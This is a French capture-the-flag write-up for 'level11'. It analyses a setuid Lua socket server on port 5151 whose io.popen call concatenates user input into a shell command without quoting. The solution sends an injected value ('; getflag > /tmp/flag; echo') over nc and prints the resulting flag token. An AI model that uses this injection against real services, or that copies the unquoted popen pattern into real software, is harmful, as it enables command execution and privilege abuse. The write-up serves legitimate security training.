# Fichier & Permissions

```bash
$> pwd
/home/user/level11
$> ls -la
-rwsr-sr-x  1 flag11  level11  668 Mar  5  2016 level11.lua*
```

Le home contient un seul fichier d'interet: level11.lua
--> Possede les droits suid de flag11


# Analyse du fichier

Le lua est un language de script.

``` bash 
$> cat level11.lua 
#!/usr/bin/env lua
local socket = require("socket")
local server = assert(socket.bind("127.0.0.1", 5151))

function hash(pass)
  prog = io.popen("echo "..pass.." | sha1sum", "r")
  data = prog:read("*all")
  prog:close()

  data = string.sub(data, 1, 40)

  return data
end


while 1 do
  local client = server:accept()
  client:send("Password: ")
  client:settimeout(60)
  local l, err = client:receive()
  if not err then
      print("trying " .. l)
      local h = hash(l)

      if h ~= "f05d1d066fb246efe0c6f7d095f909a7a0cf34a0" then
          client:send("Erf nope..\n");
      else
          client:send("Gz you dumb*\n")
      end

  end

  client:close()
end
```

Explication ligne par ligne:

1. local socket = require("socket")
    ==> Load socker library
2. local server = assert(socket.bind("127.0.0.1", 5151))
    ==> Binds socket to localhost:5151 

3. function hash(pass)
    prog = io.popen("echo "..pass.." | sha1sum", "r")
        ==> execute la commande echo arg | sha1sum dans un process separe
        ==> Renvoie un fd pour lire le resultat f05d1d066fb246efe0c6f7d095f909a7a0cf34a0
    data = prog:read("*all")
        ==> Lit selon le format *all <=> 
        ==> Les donnes de prog
    data = string.sub(data, 1, 40)
        ==> Place dans data les 40 premiers chars du resultat lu
    retourne data

4. infinit loop
    ==> Accepte une connexion entrante d'un client et demande un mot de passe
    ==> Attend la reponse du client 
    ==> Si pas d'erreur, appelle function hash sur le mdp du client
    ==> Si le hash optenu est different de f05d1d066fb246efe0c6f7d095f909a7a0cf34a0
    ==> Renvoie une string
    ==> Sinon
    ==> Renvoie une autre string
    ==> Ferme la connexion au client

On note que la socket est bind au port 5151.


# Reseau 

```bash
$> ss -tuln
tcp    LISTEN     0      32                                           127.0.0.1:5151                                                *:*     

$> curl 127.0.0.1:5151
Password: Erf nope..

$> nc 127.0.0.0 5151
Password: salut
Erf nope..
```

--> On peut raisonnablement se dire que level11.lua est deja lance et qu'il ecoute sur le port 5151


# Solution 

Il faut envoyer le bon mot de passe. Il se fera hasher et si c'est le bon, on devrait recevoir "Gz you dumb*".
Le password hashe = f05d1d066fb246efe0c6f7d095f909a7a0cf34a0.
Un site de dechiffrage basique nous donne: "NotSoEasy" mais ca ne fonctionne pas.

En revanche on peut surement injecter du code via cette ligne vulnerable:

```lua
io.popen("echo "..pass.." | sha1sum", "r")
```

--> Il manque des guillements au niveau de la concatenation ce qui nous permet d'envoyer une commande entre echo et le pipe

Le probleme est que meme si l'injection reussi, ce qui est renvoye au client est toujours une string hardcodee dans level11.lua.

Il faut donc rediriger l'output de getflag dans un fichier que flag11 peut creer et que level11 va lire, par exemple dans /tmp ou dans /dev/shm.

```bash
$> echo "; getflag > /tmp/flag; echo" | nc 127.0.0.1 5151 && cat /tmp/flag
Password: Erf nope..
Check flag.Here is your token : fa6v5ateaw21peobuub8ipe6s
```

# Websites

https://en.wikipedia.org/wiki/Lua
https://wxlua.developpez.com/tutoriels/lua/general/cours-complet/#LXIII-D
https://www.lua.org/manual/5.5/
https://www.dcode.fr/hash-sha1